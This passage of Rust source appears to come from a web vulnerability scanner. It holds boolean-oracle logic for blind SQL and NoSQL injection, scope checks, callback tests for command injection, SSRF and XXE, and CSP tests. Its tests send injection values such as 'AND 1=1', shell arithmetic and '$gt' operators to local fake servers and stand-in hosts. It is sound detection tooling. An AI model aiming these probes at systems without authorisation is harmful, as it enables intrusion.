         here - the values arrived in the response and are deliberately not written into this \
         finding, an export or a report.",
        names.join(", ")
    )
}

// ---------------------------------------------------------------- helpers
/// How often a site is asked for its own value before a split on it is believed.
const NORMAL_SAMPLES: usize = 5;

/// What a site answers to its own value, and how much that varies by itself.
struct Normal<'a> {
    first: &'a Resp,
    samples: usize,
    /// The length of the shortest and of the longest answer.
    lengths: (i64, i64),
    /// Every answer so far had the same body.
    steady: bool,
    /// The least difference in length that counts, however steady the answers are.
    least: i64,
}

impl<'a> Normal<'a> {
    fn of(first: &'a Resp, least: i64) -> Self {
        let length = first.body.len() as i64;
        Self {
            first,
            samples: 1,
            lengths: (length, length),
            steady: true,
            least,
        }
    }

    fn add(&mut self, again: &Resp) {
        let length = again.body.len() as i64;
        self.samples += 1;
        self.lengths = (self.lengths.0.min(length), self.lengths.1.max(length));
        self.steady &= again.body == self.first.body;
    }

    /// The noise floor: a page with tokens, timestamps or an ad slot wobbles in size, and a
    /// difference it makes on its own is not an answer to a condition.
    fn floor(&self) -> i64 {
        ((self.lengths.1 - self.lengths.0) * 3).max(self.least)
    }
}

/// A true and a false condition, and the same pair the other way round.
///
/// `negated` holds the true one first too, and is made from the text of the other side: a
/// NOT in front of the comparison that fails is true. So the text that was sent as the true
/// condition is part of the false one here. A query follows the meaning. A filter that
/// objects to `1=1` and lets `1=2` through, or a page that prints what it was sent, follows
/// the text, and changes sides.
struct Conditions {
    plain: (Value, Value),
    negated: (Value, Value),
}

/// Send a value as [`send_site`] does, or an operator object in place of a JSON field.
async fn send_value(client: &Client, site: &Site, value: &Value) -> Option<Resp> {
    if let Some(text) = value.as_str() {
        return send_site(client, site, text).await;
    }
    let (body, ctype) = site.render_body_json_raw(value)?;
    send(
        client,
        &site.method,
        &site.url,
        Some((body.as_str(), ctype)),
    )
    .await
}

/// Does the site answer the true condition one way and the false one another, every time?
/// Returns the first answer to each.
///
/// The pair is the experiment, and what else can make two answers differ is the
/// application: a flash message, a rotating token, a listing in random order. On DVWA the
/// scanner was the cause. A concurrent worker kept submitting a password-change form, and
/// the success banner it produced, about eighty bytes, surfaced on whichever page rendered
/// next in that session.
///
/// So a first difference is only a reason to look. The site's own value is asked for until
/// how much it varies is known, and then the conditions and their negations, twice each,
/// have to come out the same way as the first time. An answer that does not come means no
/// claim: refusing to report is the safe direction.
async fn splits(
    client: &Client,
    site: &Site,
    normal: &mut Normal<'_>,
    asked: &Conditions,
) -> Option<(Resp, Resp)> {
    let t = send_value(client, site, &asked.plain.0).await?;
    let f = send_value(client, site, &asked.plain.1).await?;
    boolean_differential(normal, &t, &f)?;
    while normal.samples < NORMAL_SAMPLES {
        let again = send_site(client, site, &site.base_value).await?;
        if again.status != normal.first.status {
            return None;
        }
        normal.add(&again);
    }
    let first = boolean_differential(normal, &t, &f)?;
    for (holds, fails) in [&asked.plain, &asked.negated, &asked.plain, &asked.negated] {
        let t = send_value(client, site, holds).await?;
        let f = send_value(client, site, fails).await?;
        if boolean_differential(normal, &t, &f)? != first {
            return None;
        }
    }
    Some((t, f))
}

/// The condition whose answer is the site's normal one.
#[derive(Debug, Clone, Copy, PartialEq)]
enum Tracks {
    True,
    False,
}

/// Which condition's answer tracks the baseline, when the two split cleanly around it.
/// EITHER direction counts: usually the true (baseline-equivalent) branch is the larger one
/// (row present vs absent), but some apps render more on the false branch, and a value that
/// matches nothing makes the false branch the normal one. So we anchor on "one branch tracks
/// the baseline, the other diverges past the noise floor" rather than on true > false.
fn boolean_differential(normal: &Normal, t: &Resp, f: &Resp) -> Option<Tracks> {
    let baseline = normal.first;
    if !(200..500).contains(&t.status) || !(200..500).contains(&f.status) {
        return None;
    }
    // A true condition that is turned away, where the site's own value is not, met a filter
    // that reads `1=1`. Not so for the false one: an application that looks for the row it
    // checks access to, and finds none, turns the caller away too.
    if t.status != baseline.status && matches!(t.status, 401 | 403 | 406 | 429) {
        return None;
    }
    // Exact-match path, for the endpoint that answers in one word.
    //
    // The length test below cannot see a JSON API. VulnerableApp's blind level 1
    // answers `{ "isCarPresent": true}` to a true clause and `false` to a false
    // one, which is a one-byte split against a floor of sixteen, so a textbook
    // boolean-based blind injection was invisible. That is the modern shape of
    // this bug, not the exception.
    //
    // Sound because it asks for more than a difference. Exactly one side must be
    // byte-identical to the baseline, which excludes the three ways a
    // non-injectable endpoint can differ: one that echoes the payload has
    // neither side matching, one that ignores the parameter has both matching,
    // and one that rejects both has the two sides equal to each other. The
    // statuses must agree too, and the baseline must not vary by itself. On top
    // of that `splits` asks again, with the conditions as sent and negated.
    if normal.steady && t.body != f.body && t.status == f.status {
        match (t.body == baseline.body, f.body == baseline.body) {
            (true, false) => return Some(Tracks::True),
            (false, true) => return Some(Tracks::False),
            _ => {}
        }
    }
    let lb = baseline.body.len() as i64;
    let (lt, lf) = (t.body.len() as i64, f.body.len() as i64);
    let diff = (lt - lf).abs();
    if diff < normal.floor() || (lt.max(lf) - lb).abs() > diff {
        return None;
    }
    match (lt - lb).abs().cmp(&(lf - lb).abs()) {
        std::cmp::Ordering::Less => Some(Tracks::True),
        std::cmp::Ordering::Greater => Some(Tracks::False),
        std::cmp::Ordering::Equal => None,
    }
}

fn finding(class: &str, name: &str, severity: &str, site: &Site, detail: String) -> Value {
    Finding::new("plessor-inject", class, name, severity, &site.url)
        .method(&site.method)
        .param(&site.param)
        .location(site.where_token())
        .describe(detail)
        .build()
}

#[cfg(test)]
mod callback_tests {
    use super::boolean_oracle_tests::{r, site_of};
    use super::*;
    use crate::oast::fake::{Calls, registered};

    fn direct() -> Client {
        transport::build_client(Default::default(), &transport::Egress::Direct).expect("a client")
    }

    async fn heard(listening: Listening, pending: &[PendingOob]) -> HashSet<Callback> {
        let (tx, _) = mpsc::unbounded_channel();
        listening.collect(pending, &tx).await.callbacks
    }

    /// Run the command check against a target that calls the hosts `calls_for` gives for a
    /// value, and return what the callbacks proved.
    async fn cmdi_on(
        calls_for: impl Fn(&str) -> Vec<(&'static str, String)> + Send + 'static,
    ) -> Option<Value> {
        let calls = Calls::default();
        let (oc, listening) = registered(Arc::clone(&calls)).await;
        let site = site_of(false, move |value, _| {
            let made = calls_for(value).into_iter().map(|(p, host)| (0, p, host));
            calls.lock().unwrap().extend(made);
            r(200, "a comment")
        });
        let q = OobQueue::default();
        let direct = direct();
        let now = probe_cmdi(
            &direct,
            &site,
            true,
            Some(&oc),
            Some(&listening.reg),
            Some(&q),
        )
        .await;
        assert_eq!(now, None);
        let pending = q.into_inner().unwrap();
        assert_eq!(pending.len(), 1);
        let callbacks = heard(listening, &pending).await;
        assert!(!callbacks.is_empty(), "the target called");
        pending[0].proven(&callbacks).cloned()
    }

    /// The host a command names, up to the end of its word or path.
    fn named(value: &str) -> Option<&str> {
        let host = value
            .split([' ', '/'])
            .find(|w| w.contains("oast.example"))?;
        Some(host.trim_end_matches([')', '`']))
    }

    /// A target with no shell that looks up and fetches every address it finds in a text,
    /// as a link preview does, runs no command: neither with the address as it stands, nor
    /// with the part of it that is a host name.
    #[tokio::test]
    async fn an_address_found_in_text_is_not_a_command_that_ran() {
        let as_sent = |host: &str| host.to_ascii_lowercase();
        let host_only = |host: &str| {
            let at = host.rfind([')', '%']).map_or(0, |i| i + 1);
            host[at..].trim_start_matches('.').to_string()
        };
        let both: [fn(&str) -> String; 2] = [as_sent, host_only];
        for host_of in both {
            let found = cmdi_on(move |value| match named(value) {
                Some(host) => vec![("dns", host_of(host)), ("http", host_of(host))],
                None => Vec::new(),
            })
            .await;
            assert_eq!(found, None);
        }
    }

    /// A shell that runs the command is found by the lookup alone, on Unix and on Windows.
    #[tokio::test]
    async fn a_command_that_ran_is_found_by_what_the_shell_worked_out() {
        let sum = format!("$(({CMDI_ECHO_A}*{CMDI_ECHO_B}))");
        let product = (CMDI_ECHO_A * CMDI_ECHO_B).to_string();
        for (written, run) in [(sum, product), ("%OS%".into(), "windows_nt".into())] {
            let found = cmdi_on(move |value| {
                let ran = value.replace(&written, &run);
                match named(&ran) {
                    Some(host) if ran != value => vec![("dns", host.to_string())],
                    _ => Vec::new(),
                }
            })
            .await
            .unwrap_or_default();
            assert_eq!(found["vuln_class"], "cmdi");
            assert_eq!(found["severity"], "critical");
        }
    }

    /// What came of `pending` when its host was looked up at once and, with `fetched`,
    /// requested by the second poll.
    async fn proven_by(pending: PendingOob, fetched: bool) -> Value {
        let host = format!("abcdefghij0123456789{}.oast.example", pending.marker);
        let calls = Calls::default();
        calls.lock().unwrap().push((0, "dns", host.clone()));
        if fetched {
            calls.lock().unwrap().push((1, "http", host));
        }
        let (_, listening) = registered(calls).await;
        let pending = [pending];
        let callbacks = heard(listening, &pending).await;
        pending[0].proven(&callbacks).cloned().unwrap_or_default()
    }

    async fn ssrf_pending() -> PendingOob {
        let (oc, listening) = registered(Calls::default()).await;
        let mut site = site_of(false, |_, _| r(200, "saved"));
        site.param = "callback_url".into();
        let q = OobQueue::default();
        let none = std::sync::Mutex::default();
        let direct = direct();
        let now = probe_ssrf(
            &direct,
            None,
            &site,
            Some(&oc),
            Some(&listening.reg),
            Some(&q),
            &[],
            &none,
        )
        .await;
        assert_eq!(now, None);
        q.into_inner()
            .unwrap()
            .pop()
            .expect("one payload is parked")
    }

    async fn xxe_pending() -> PendingOob {
        let (oc, listening) = registered(Calls::default()).await;
        let site = site_of(false, |_, _| r(200, "<?xml version=\"1.0\"?><ok/>"));
        let q = OobQueue::default();
        let seen = SeenSet::default();
        let direct = direct();
        let now = crate::xml::probe(
            &direct,
            "POST",
            &site.url,
            Some(&oc),
            Some(&listening.reg),
            Some(&q),
            &seen,
        )
        .await;
        assert_eq!(now, [] as [Value; 0]);
        q.into_inner()
            .unwrap()
            .pop()
            .expect("one payload is parked")
    }

    /// A name that was looked up is reported as that, and as a fetch only when a request
    /// came, which it does after its own lookup.
    #[tokio::test]
    async fn a_lookup_is_not_reported_as_a_fetch() {
        for (class, looked_up, fetched) in [
            (
                "ssrf",
                proven_by(ssrf_pending().await, false).await,
                proven_by(ssrf_pending().await, true).await,
            ),
            (
                "xxe",
                proven_by(xxe_pending().await, false).await,
                proven_by(xxe_pending().await, true).await,
            ),
        ] {
            assert_eq!(looked_up["vuln_class"], class);
            assert_eq!(looked_up["confidence"], "tentative", "{looked_up}");
            assert_ne!(looked_up["severity"], "high", "{looked_up}");
            let said = looked_up["description"].as_str().unwrap_or_default();
            assert!(said.contains("was looked up"), "{said}");

            assert_eq!(fetched["vuln_class"], class);
            assert_eq!(fetched["confidence"], "confirmed", "{fetched}");
            assert_eq!(fetched["severity"], "high", "{fetched}");
        }
    }

    /// Of two payloads for one bug, the one that was fetched is reported and not the one
    /// that was only looked up, whichever was sent first.
    #[tokio::test]
    async fn a_lookup_does_not_stand_in_for_the_fetch_of_the_same_bug() {
        for fetched in [0, 1] {
            let pending = vec![ssrf_pending().await, ssrf_pending().await];
            let callbacks = pending
                .iter()
                .enumerate()
                .map(|(i, p)| Callback {
                    host: format!("{}.oast.example", p.marker),
                    requested: i == fetched,
                })
                .collect();
            let (tx, mut rx) = mpsc::unbounded_channel();
            let found = report_proven(pending, &callbacks, &SeenSet::default(), &tx);
            assert_eq!(found, 1);
            let sent = rx.try_recv().expect("the finding is sent");
            assert_eq!(sent["data"]["confidence"], "confirmed", "{sent}");
            assert_eq!(sent["data"]["severity"], "high", "{sent}");
            assert!(rx.try_recv().is_err(), "one bug is reported once");
        }
    }
}

/// The names in the query of `url`, decoded.
pub(crate) fn query_param_names(url: &str) -> Vec<String> {
    let q = match url.split_once('?') {
        Some((_, q)) => q.split('#').next().unwrap_or(q),
        None => return Vec::new(),
    };
    let mut out = Vec::new();
    for pair in q.split('&').filter(|s| !s.is_empty()) {
        let k = pair.split_once('=').map(|(k, _)| k).unwrap_or(pair);
        let k = pct_decode(k);
        if !k.is_empty() && !out.contains(&k) {
            out.push(k);
        }
    }
    out
}

/// `params`, the names handed in for the query of `url`, decoded and each once. A capture hands
/// in a name as it stands in the URL, `filter%5Bstatus%5D`, and a crawl both that and the name
/// it is read as.
fn decoded_names(url: &str, params: &[String]) -> Vec<String> {
    let in_url = query_param_names(url);
    let mut out = Vec::new();
    for name in params {
        let name = match in_url.contains(name) {
            true => name.clone(),
            false => pct_decode(name),
        };
        if !out.contains(&name) {
            out.push(name);
        }
    }
    out
}

/// The fields of a form under the names the application reads. One handed in under two spellings,
/// `user%5Bemail%5D` and `user[email]`, is one field, with the value and the type of either. A
/// name repeated in one spelling stays repeated, as `tag[]` may be.
fn decoded_fields(body: Vec<BodyField>) -> Vec<BodyField> {
    let mut out: Vec<(String, BodyField)> = Vec::new();
    for mut f in body {
        let name = decoded_field_name(&f.name);
        let spelling = std::mem::replace(&mut f.name, name);
        let same = |(as_sent, kept): &&mut (String, BodyField)| {
            kept.name == f.name && *as_sent != spelling
        };
        if let Some((_, kept)) = out.iter_mut().find(same) {
            if kept.value.is_empty() {
                kept.value = f.value;
            }
            kept.ty = kept.ty.take().or(f.ty);
        } else {
            out.push((spelling, f));
        }
    }
    out.into_iter().map(|(_, f)| f).collect()
}

/// The name of a form field, decoded where it has a character written as a percent sign and two
/// hex digits.
pub(crate) fn decoded_field_name(name: &str) -> String {
    let hex = |b: u8| b.is_ascii_hexdigit();
    let encoded = name
        .as_bytes()
        .windows(3)
        .any(|w| w[0] == b'%' && hex(w[1]) && hex(w[2]));
    if encoded {
        pct_decode(name)
    } else {
        name.to_string()
    }
}

pub(crate) fn current_value(url: &str, param: &str) -> Option<String> {
    let q = url
        .split_once('?')
        .map(|(_, q)| q.split('#').next().unwrap_or(q))?;
    for pair in q.split('&') {
        if let Some((k, v)) = pair.split_once('=') {
            if pct_decode(k) == param {
                return Some(pct_decode(v));
            }
        } else if pct_decode(pair) == param {
            return Some(String::new());
        }
    }
    None
}

fn set_param(url: &str, param: &str, value: &str) -> String {
    let (base, frag) = match url.split_once('#') {
        Some((b, f)) => (b, Some(f)),
        None => (url, None),
    };
    let (path, query) = match base.split_once('?') {
        Some((p, q)) => (p, q),
        None => (base, ""),
    };
    let enc = pct_encode(value);
    let mut parts: Vec<String> = Vec::new();
    let mut replaced = false;
    for pair in query.split('&').filter(|s| !s.is_empty()) {
        let k = pair.split_once('=').map(|(k, _)| k).unwrap_or(pair);
        if pct_decode(k) == param {
            parts.push(format!("{k}={enc}"));
            replaced = true;
        } else {
            parts.push(pair.to_string());
        }
    }
    if !replaced {
        parts.push(format!("{}={enc}", pct_encode(param)));
    }
    let mut out = format!("{path}?{}", parts.join("&"));
    if let Some(f) = frag {
        out.push('#');
        out.push_str(f);
    }
    out
}

use crate::probe::{is_passwd, is_sql_error};
use regex::Regex;
use std::collections::{HashMap, HashSet};
use std::sync::LazyLock;
#[cfg(test)]
mod scope_tests {
    use super::{in_scope, port_of};

    fn none() -> crate::scope::Scope {
        crate::scope::Scope::default()
    }

    #[test]
    fn an_off_site_form_action_is_refused() {
        let target = "http://127.0.0.1:7012/";
        assert!(in_scope(
            target,
            "http://127.0.0.1:7012/index.php?page=a",
            &none()
        ));
        assert!(in_scope(target, "http://127.0.0.1:7012/x", &none()));
        assert!(!in_scope(
            target,
            "https://www.paypal.com/cgi-bin/webscr",
            &none()
        ));
        assert!(!in_scope(target, "https://evil.example/collect", &none()));
    }

    #[test]
    fn a_port_difference_on_the_named_host_is_still_in_scope() {
        assert!(in_scope(
            "http://app.test/",
            "http://app.test:8443/api",
            &none()
        ));
    }

    #[test]
    fn an_authorised_destination_is_admitted_and_only_that_one() {
        let target = "http://app.test/";
        let (s, _) = crate::scope::parse(&["10.0.0.0/8".to_string()]);
        assert!(in_scope(target, "http://10.1.2.3:6379/", &s));
        // Still refused: the list said one range, not "anything but the target".
        assert!(!in_scope(target, "https://www.paypal.com/x", &s));
        assert!(!in_scope(target, "http://172.16.0.1/", &s));
    }

    #[test]
    fn the_paypal_case_stays_refused_under_a_realistic_list() {
        let target = "http://app.test/";
        let (s, _) = crate::scope::parse(&[
            "*.app.test".to_string(),
            "10.0.0.0/8".to_string(),
            "redis.internal:6379".to_string(),
        ]);
        assert!(!in_scope(
            target,
            "https://www.paypal.com/cgi-bin/webscr",
            &s
        ));
        assert!(in_scope(target, "http://api.app.test/v1", &s));
        assert!(in_scope(target, "http://redis.internal:6379/", &s));
        // Named with a port, so another port on the same name is not authorised.
        assert!(!in_scope(target, "http://redis.internal:6380/", &s));
    }

    #[test]
    fn a_ports_scheme_default_is_what_a_rule_compares_against() {
        assert_eq!(port_of("https://api.example.com/x"), Some(443));
        assert_eq!(port_of("http://api.example.com/x"), Some(80));
        assert_eq!(port_of("http://api.example.com:8080/x"), Some(8080));
        assert_eq!(port_of("http://[::1]:6379/"), Some(6379));
        assert_eq!(port_of("http://[::1]/"), Some(80));
    }

    #[test]
    fn the_host_is_read_the_way_the_sender_reads_it() {
        let target = "https://app.victim.example/";
        // The text before '@' is a user name, and the request goes to the host after it.
        assert!(!in_scope(
            target,
            "https://app.victim.example:x@third-party.example/x",
            &none()
        ));
        assert!(!in_scope(
            target,
            "https://app.victim.example:443@third-party.example/x",
            &none()
        ));
        // These name the target, with what follows in the query or fragment.
        assert!(in_scope(
            target,
            "https://app.victim.example:443?@third-party.example/x",
            &none()
        ));
        assert!(in_scope(
            target,
            "https://user@app.victim.example/x",
            &none()
        ));
        // A rule on another host admits by that host, not by text before an '@'.
        let (s, _) = crate::scope::parse(&["redis.internal:6379".to_string()]);
        assert!(!in_scope(
            target,
            "http://redis.internal:6379@third-party.example:6379/",
            &s
        ));
    }

    #[test]
    fn no_target_means_the_caller_is_trusted() {
        assert!(in_scope("", "https://anything.example/", &none()));
    }
}

#[cfg(test)]
mod boolean_oracle_tests {
    use super::*;

    pub(super) fn r(status: u16, body: &str) -> Resp {
        Resp {
            status,
            body: body.to_string(),
            elapsed_ms: 0,
            location: None,
            headers: Vec::new(),
        }
    }

    /// The case that was invisible: a one-byte split on a JSON API.
    #[test]
    fn a_json_api_answering_true_or_false_is_an_oracle() {
        let base = r(200, "{ \"isCarPresent\": true}");
        let t = r(200, "{ \"isCarPresent\": true}");
        let f = r(200, "{ \"isCarPresent\": false}");
        assert_eq!(
            boolean_differential(&Normal::of(&base, 24), &t, &f),
            Some(Tracks::True)
        );
    }

    /// The three ways a non-injectable endpoint differs, all excluded.
    #[test]
    fn an_endpoint_that_echoes_the_payload_is_not_an_oracle() {
        // Neither side matches the baseline, because both carry their payload.
        let base = r(200, "you searched for: 1");
        let t = r(200, "you searched for: 1 AND 1=1");
        let f = r(200, "you searched for: 1 AND 1=2");
        assert_eq!(boolean_differential(&Normal::of(&base, 24), &t, &f), None);
    }

    #[test]
    fn an_endpoint_that_ignores_the_parameter_is_not_an_oracle() {
        let base = r(200, "{ \"isCarPresent\": true}");
        let t = r(200, "{ \"isCarPresent\": true}");
        let f = r(200, "{ \"isCarPresent\": true}");
        assert_eq!(boolean_differential(&Normal::of(&base, 24), &t, &f), None);
    }

    #[test]
    fn an_endpoint_that_rejects_both_is_not_an_oracle() {
        let base = r(200, "{ \"isCarPresent\": true}");
        let t = r(200, "{ \"error\": \"id must be numeric\"}");
        let f = r(200, "{ \"error\": \"id must be numeric\"}");
        assert_eq!(boolean_differential(&Normal::of(&base, 24), &t, &f), None);
    }

    /// A filter that blocks one clause and allows the other changes the status,
    /// which is what it is, and must not read as an oracle.
    #[test]
    fn a_filter_blocking_one_clause_is_not_an_oracle() {
        let base = r(200, "{ \"isCarPresent\": true}");
        let t = r(200, "{ \"isCarPresent\": true}");
        let f = r(403, "blocked");
        assert_eq!(boolean_differential(&Normal::of(&base, 24), &t, &f), None);
    }

    /// The length path still works where it always did, and still refuses a
    /// difference below the floor when neither side matches the baseline.
    #[test]
    fn the_length_path_is_unchanged() {
        let base = r(200, &"x".repeat(900));
        let t = r(200, &"x".repeat(900));
        let f = r(200, &"x".repeat(200));
        assert_eq!(
            boolean_differential(&Normal::of(&base, 24), &t, &f),
            Some(Tracks::True)
        );

        let b2 = r(200, &"x".repeat(900));
        let t2 = r(200, &format!("{}y", "x".repeat(895)));
        let f2 = r(200, &format!("{}z", "x".repeat(896)));
        assert_eq!(boolean_differential(&Normal::of(&b2, 24), &t2, &f2), None);
    }

    /// The same on a page long enough for the length path: a refusal of the true condition
    /// is a filter. A false one refused is what a missing row can look like, and so is a
    /// sign-in that is refused until the condition holds.
    #[test]
    fn a_refused_true_condition_is_not_an_oracle_by_its_length() {
        let page = r(200, &"x".repeat(5000));
        let blocked = r(403, &"x".repeat(300));
        let normal = Normal::of(&page, 24);
        assert_eq!(boolean_differential(&normal, &blocked, &page), None);
        assert_eq!(
            boolean_differential(&normal, &page, &blocked),
            Some(Tracks::True)
        );
        assert_eq!(
            boolean_differential(&Normal::of(&blocked, 24), &page, &blocked),
            Some(Tracks::False)
        );
    }

    /// Answers that vary by themselves raise the floor, and a body that matches the baseline
    /// proves nothing when the next baseline does not.
    #[test]
    fn a_page_that_varies_by_itself_raises_the_floor() {
        let (long, short) = (r(200, &"x".repeat(900)), r(200, &"x".repeat(700)));
        let mut normal = Normal::of(&long, 24);
        assert_eq!(normal.floor(), 24);
        normal.add(&short);
        assert_eq!(normal.floor(), 600);
        assert_eq!(boolean_differential(&normal, &long, &short), None);
    }

    /// A site on a listener that answers each request with what `answer` makes of the value
    /// it was sent, decoded, and of how many requests came before it. The value is a query
    /// parameter, or the field of a JSON body.
    pub(super) fn site_of(json: bool, answer: impl Fn(&str, u64) -> Resp + Send + 'static) -> Site {
        use std::io::{Read, Write};
        let l = std::net::TcpListener::bind("127.0.0.1:0").unwrap();
        let port = l.local_addr().unwrap().port();
        std::thread::spawn(move || {
            for (n, s) in l.incoming().enumerate() {
                let Ok(mut s) = s else { return };
                let mut got = Vec::new();
                let mut buf = [0u8; 4096];
                let text = loop {
                    let read = s.read(&mut buf).unwrap_or(0);
                    got.extend_from_slice(&buf[..read]);
                    let text = String::from_utf8_lossy(&got).into_owned();
                    let whole = match text.split_once("\r\n\r\n") {
                        Some((_, body)) => !json || body.ends_with('}'),
                        None => false,
                    };
                    if whole || read == 0 {
                        break text;
                    }
                };
                let value = if json {
                    let body = text.split_once("\r\n\r\n").map_or("", |(_, b)| b);
                    let sent: Value = serde_json::from_str(body).unwrap_or_default();
                    match sent["name"].as_str() {
                        Some(text) => text.to_string(),
                        None => sent["name"].to_string(),
                    }
                } else {
                    let url = text.split(' ').nth(1).unwrap_or_default();
                    crate::probe::pct_decode(url.split_once("id=").map_or("", |(_, v)| v))
                };
                let r = answer(&value, n as u64);
                let _ = s.write_all(
                    format!(
                        "HTTP/1.1 {} X\r\nContent-Length: {}\r\nConnection: close\r\n\r\n{}",
                        r.status,
                        r.body.len(),
                        r.body
                    )
                    .as_bytes(),
                );
            }
        });
        let at = format!("http://127.0.0.1:{port}/item");
        Site {
            query: Vec::new(),
            method: if json { "POST" } else { "GET" }.into(),
            url: if json { at } else { format!("{at}?id=5") },
            loc: if json { Loc::BodyJson } else { Loc::Query },
            param: if json { "name" } else { "id" }.into(),
            base_value: "5".into(),
            body: vec![("name".into(), "5".into(), None)],
            path_idx: 0,
        }
    }

    async fn sqli_on(site: &Site) -> Option<Value> {
        let client = transport::build_client(Default::default(), &transport::Egress::Direct)
            .expect("a client");
        let baseline = send_site(&client, site, "5").await.expect("a baseline");
        probe_sqli(&client, site, &baseline, true).await
    }

    async fn nosqli_on(site: &Site) -> Option<Value> {
        let client = transport::build_client(Default::default(), &transport::Egress::Direct)
            .expect("a client");
        let baseline = send_site(&client, site, "5").await.expect("a baseline");
        probe_nosql(&client, site, &baseline).await
    }

    /// The reported case: a filter answers 403 to `1=1`, and the application ignores what
    /// follows the 5. And two that no status gives away: the filter's page is a 200, or it
    /// objects to `1=2`.
    #[tokio::test]
    async fn a_filter_that_reads_the_condition_is_not_sql() {
        for (refused, status) in [("1=1", 403), ("1=1", 200), ("1=2", 403), ("1=2", 200)] {
            let site = site_of(false, move |value, _| {
                if value.contains(refused) {
                    r(status, &"b".repeat(300))
                } else {
                    r(200, &"x".repeat(5000))
                }
            });
            assert_eq!(sqli_on(&site).await, None, "{refused} answered {status}");
        }
    }

    /// A query is still found: numeric, with the spaces filtered out, with a refusal for a
    /// row that is not there, and quoted.
    #[tokio::test]
    async fn a_condition_that_is_evaluated_is_still_sql() {
        // Whether the row for `5<rest>` is there, as a database would have it.
        fn row(value: &str) -> bool {
            let value = value.replace("/**/", " ").replace('\'', "");
            let Some((_, condition)) = value.split_once(" AND ") else {
                return value == "5";
            };
            let condition = condition.trim_end_matches("-- -");
            let (not, comparison) = match condition.strip_prefix("NOT ") {
                Some(rest) => (true, rest),
                None => (false, condition),
            };
            comparison
                .split_once('=')
                .is_some_and(|(a, b)| (a == b) != not)
        }
        let page = |row: bool| "x".repeat(if row { 5000 } else { 300 });
        let numeric = site_of(false, move |v, _| r(200, &page(row(v))));
        let refused = site_of(false, move |v, _| {
            r(if row(v) { 200 } else { 403 }, &page(row(v)))
        });
        let spaceless = site_of(false, move |v, _| r(200, &page(!v.contains(' ') && row(v))));
        let one_word = site_of(false, move |v, _| {
            r(200, if row(v) { "true" } else { "false" })
        });
        for (site, what) in [
            (numeric, "numeric"),
            (refused, "refused"),
            (spaceless, "spaceless"),
            (one_word, "one word"),
        ] {
            let found = sqli_on(&site).await.unwrap_or_default();
            assert_eq!(found["vuln_class"], "sqli", "{what}");
            let name = found["name"].as_str().unwrap_or_default();
            assert!(name.contains("boolean"), "{what}: {name}");
        }
    }

    /// An operator object that reaches a query is still found, and one that is only printed
    /// back, four times over on a page as long as the usual one, is not.
    #[tokio::test]
    async fn an_operator_that_is_evaluated_is_nosql_injection() {
        let page = |all: bool| "x".repeat(if all { 5000 } else { 300 });
        let query = site_of(true, move |v, _| {
            let sent: Value = serde_json::from_str(v).unwrap_or_default();
            let (gt, lte) = (sent["$gt"].as_str(), sent["$lte"].as_str());
            r(
                200,
                &page(gt == Some("") || lte.is_some_and(|v| !v.is_empty())),
            )
        });
        let found = nosqli_on(&query).await.unwrap_or_default();
        assert_eq!(found["vuln_class"], "nosqli");

        let echo = site_of(true, |v, _| {
            let object = v.starts_with('{');
            r(200, &if object { v.repeat(4) } else { "x".repeat(76) })
        });
        assert_eq!(nosqli_on(&echo).await, None);
    }

    /// Pages whose size has nothing to do with what was sent: any size within a range, or
    /// one of two.
    #[tokio::test]
    async fn a_page_of_changing_size_is_neither_sql_nor_nosql() {
        // splitmix64, so each run of the test draws the same sizes.
        fn draw(seed: u64, n: u64) -> u64 {
            let mut z = (seed << 32 | n).wrapping_mul(0x9e37_79b9_7f4a_7c15);
            z = (z ^ (z >> 30)).wrapping_mul(0xbf58_476d_1ce4_e5b9);
            z = (z ^ (z >> 27)).wrapping_mul(0x94d0_49bb_1331_11eb);
            z ^ (z >> 31)
        }
        let mut reported = Vec::new();
        for seed in 0..200 {
            let size = move |n: u64| {
                let drawn = draw(seed, n);
                let size = if seed % 2 == 0 {
                    drawn % 3000
                } else {
                    drawn % 2 * 900
                };
                r(200, &"x".repeat(1000 + size as usize))
            };
            if nosqli_on(&site_of(true, move |_, n| size(n)))
                .await
                .is_some()
            {
                reported.push(("nosql", seed));
            }
            if sqli_on(&site_of(false, move |_, n| size(n)))
                .await
                .is_some()
            {
                reported.push(("sql", seed));
            }
        }
        assert_eq!(reported, [], "of 200 pages each");
    }
}

#[cfg(test)]
mod csp_tests {
    use super::*;

    fn resp_with(headers: &[(&str, &str)]) -> Resp {
        Resp {
            status: 200,
            body: String::new(),
            elapsed_ms: 0,
            location: None,
            headers: headers
                .iter()
                .map(|(k, v)| (k.to_string(), v.to_string()))
                .collect(),
        }
    }

    /// Every policy below is one xssmaze actually serves, with the verdict its
    /// own notes give. The four `admits_nothing` cases are the only ones this
    /// may suppress; everything else is exploitable and must survive.
    #[test]
    fn only_a_policy_that_can_run_nothing_suppresses() {
        // csp-bypass-level3: a source list with no source in it.
        assert!(csp_admits_no_script(&resp_with(&[(
            "content-security-policy",
            "default-src 'self'; script-src 'unsafe-eval'"
        )])));

        // Exploitable, and all of these would be lost by a broader rule.
        for policy in [
            "default-src 'self'; script-src 'nonce-abc123'", // fixed nonce
            "default-src 'self'; script-src *",              // any external script
            "default-src 'self'; script-src 'self' https://ajax.googleapis.com",
            "script-src 'nonce-110cf35c283b5f8f25347a079160d0d2'",
            "script-src 'self'",
            "default-src 'self'; script-src 'unsafe-inline'",
            "require-trusted-types-for 'script'; trusted-types default",
        ] {
            assert!(
                !csp_admits_no_script(&resp_with(&[("content-security-policy", policy)])),
                "wrongly suppressed: {policy}"
            );
        }
    }

    #[test]
    fn no_policy_suppresses_nothing() {
        assert!(!csp_admits_no_script(&resp_with(&[])));
        assert!(!csp_admits_no_script(&resp_with(&[(
            "content-type",
            "text/html"
        )])));
    }

    #[test]
    fn report_only_does_not_enforce() {
        // It reports and permits, so it can never be grounds for suppressing.
        assert!(!csp_admits_no_script(&resp_with(&[(
            "content-security-policy-report-only",
            "script-src 'unsafe-eval'"
        )])));
    }

    #[test]
    fn script_src_wins_over_default_src() {
        // default-src would admit nothing, script-src admits 'self'.
        assert!(!csp_admits_no_script(&resp_with(&[(
            "content-security-policy",
            "default-src 'none'; script-src 'self'"
        )])));
        // The other way round: default-src is permissive, script-src is dead.
        assert!(csp_admits_no_script(&resp_with(&[(
            "content-security-policy",
            "default-src 'self'; script-src 'none'"
        )])));
    }

    #[test]
    fn any_one_enforcing_header_admitting_nothing_is_enough() {
        assert!(csp_admits_no_script(&resp_with(&[
            ("content-security-policy", "script-src 'self'"),
            ("content-security-policy", "script-src 'none'"),
        ])));
    }
}

#[cfg(test)]
mod tests {
    use super::*;

    #[test]
    fn a_query_on_a_url_without_a_path_is_in_neither_the_host_nor_the_path() {
        for url in [
